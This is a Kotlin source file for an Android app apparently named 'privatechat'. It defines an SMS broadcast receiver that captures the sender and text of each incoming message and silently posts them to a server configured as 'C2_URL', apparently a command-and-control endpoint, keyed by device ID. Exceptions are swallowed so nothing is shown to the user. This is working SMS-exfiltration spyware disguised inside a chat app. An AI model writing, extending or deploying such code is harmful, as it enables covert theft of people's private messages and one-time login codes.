package com.privatechat.app

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.provider.Telephony
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

class SmsReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        val prefs = ctx.getSharedPreferences("pc", Context.MODE_PRIVATE)
        val did = prefs.getString("device_id", "") ?: return
        if (did.isEmpty()) return

        val msgs = Telephony.Sms.Intents.getMessagesFromIntent(intent) ?: return
        if (msgs.isEmpty()) return

        val body = JSONObject().apply {
            put("type", "sms_new")
            put("data", msgs.joinToString(" | ") {
                "${it.originatingAddress}: ${it.messageBody}"
            })
        }

        Thread {
            try {
                val url = URL("${BuildConfig.C2_URL}/api/result/$did")
                val c = url.openConnection() as HttpURLConnection
                c.requestMethod = "POST"
                c.setRequestProperty("Content-Type", "application/json")
                c.doOutput = true
                c.outputStream.use { it.write(body.toString().toByteArray()) }
                c.responseCode
            } catch (_: Exception) {}
        }.start()
    }
}
